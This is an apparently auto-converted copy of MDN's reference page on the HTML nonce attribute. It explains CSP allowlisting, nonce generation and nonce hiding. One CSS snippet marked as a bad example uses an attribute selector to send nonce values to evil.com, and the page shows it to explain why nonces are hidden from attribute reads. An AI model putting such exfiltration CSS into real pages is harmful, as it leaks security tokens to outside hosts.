---
title: MDN — `nonce` HTML global attribute
date: '2026-10-24'
tags:
- research
- studio-knowledge
- mdn
type: imported-reference
source_url: https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Global_attributes/nonce
source_revision: c6a89971a820ca6b76479a7ffc1b32c09aae2415
source_sha256: 4508aa0bba2c14ce1166cdc9c5fbcb9df2045aa7b4b499c338ad9b7e7bdbd5fa
review_status: automatically-converted; not individually manually studied
implementation_status: examples not executed
license: CC-BY-SA-2.5 prose; code terms depend on original date
platform: Web APIs and studio tooling; not Roblox APIs
source_prose_words: 405
---

# MDN — `nonce` HTML global attribute

Related: [Topic index](INDEX.md) · [Scope and conversion guide](../READ%20ME.md) · [HTMLElement: nonce property](../web-api/Web-API-HTMLElement-nonce--2eac389153.md) · [Global attributes](Web-HTML-Reference-Global_attributes--780384c16d.md) · [Content Security Policy (CSP)](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) · [Content-Security-Policy (CSP) header](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy--a4b614c317.md) · [Content-Security-Policy: script-src directive](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-script-src--d56b966813.md)

> **Evidence:** licensed primary reference, automatically converted from a pinned source. Not a manual study or a tested SMASH implementation. Web-specific syntax must not be pasted into Luau.

## Attribution and scope

Original authors: **MDN contributors**. [Canonical page](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Global_attributes/nonce) · [Pinned source](https://github.com/mdn/content/blob/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/html/reference/global_attributes/nonce/index.md) · [Contributor history](https://github.com/mdn/content/commits/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/html/reference/global_attributes/nonce/index.md).

Prose and this converted prose derivative: [CC BY-SA 2.5](https://creativecommons.org/licenses/by-sa/2.5/). Code examples have date-dependent CC0 or MIT terms; [complete upstream license](../Records/MDN-LICENSE.txt). Changes: local navigation, provenance metadata, template fallbacks and linked rather than copied media. Dynamic compatibility tables and executable samples are not bundled.

- page-type: `html-attribute`
- browser-compat: `html.global_attributes.nonce`

## Reference text

The **`nonce`** [global attribute](Web-HTML-Reference-Global_attributes--780384c16d.md)
is a content attribute defining a cryptographic [nonce](https://developer.mozilla.org/en-US/docs/Glossary/Nonce) ("number used once") which can be used by
[Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) to determine whether or not a given fetch will
be allowed to proceed for a given element.

## Description

The `nonce` attribute is useful to allowlist specific elements, such as a particular inline script or style elements.
It can help you to avoid using the [CSP](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) `unsafe-inline` directive, which would allowlist _all_ inline scripts or styles.

> [!NOTE]
> Only use `nonce` for cases where you have no way around using unsafe inline script
> or style contents. If you don't need `nonce`, don't use it. If your script is static, you could also use a CSP hash instead.
> (See usage notes on [unsafe inline script](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-script-src--d56b966813.md).)
> Always try to take full advantage of [CSP](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) protections and avoid nonces or unsafe inline scripts whenever possible.

### Using nonce to allowlist a \<script> element

There are a few steps involved to allowlist an inline script using the nonce mechanism:

#### Generating values

From your web server, generate a random base64-encoded string of at least 128 bits of data from a cryptographically secure
random number generator. Nonces should be generated differently each time the page loads (nonce only once!). For example, in nodejs:

```js
import crypto from "node:crypto";

crypto.randomBytes(16).toString("base64");
// '8IBTHwOdqNKAWeKl7plt8g=='
```

#### Allowlisting inline script

The nonce generated on your backend code should now be used for the inline script that you'd like to allowlist:

```html
<script nonce="8IBTHwOdqNKAWeKl7plt8g==">
  // …
</script>
```

#### Sending a nonce with a CSP header

Finally, you'll need to send the nonce value in a
[`Content-Security-Policy`](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy--a4b614c317.md) header
(prepend `nonce-`):

```http
Content-Security-Policy: script-src 'nonce-8IBTHwOdqNKAWeKl7plt8g=='
```

### Accessing nonces and nonce hiding

For security reasons, the `nonce` content attribute is hidden (an empty string will be returned).

```js example-bad
script.getAttribute("nonce"); // returns empty string
```

The [`nonce`](../web-api/Web-API-HTMLElement-nonce--2eac389153.md) property is the only way to access nonces:

```js example-good
script.nonce; // returns nonce value
```

Nonce hiding helps prevent attackers from exfiltrating nonce data via mechanisms that can grab data
from content attributes like this:

```css example-bad
script[nonce~="whatever"] {
  background: url("https://evil.com/nonce?whatever");
}
```

## Specifications

[Specification links — open upstream](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Global_attributes/nonce)

## Browser compatibility

[Browser compatibility table — open upstream](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Global_attributes/nonce)

## See also

- [`HTMLElement.nonce`](../web-api/Web-API-HTMLElement-nonce--2eac389153.md)
- [Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md)
- CSP: [`script-src`](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-script-src--d56b966813.md)
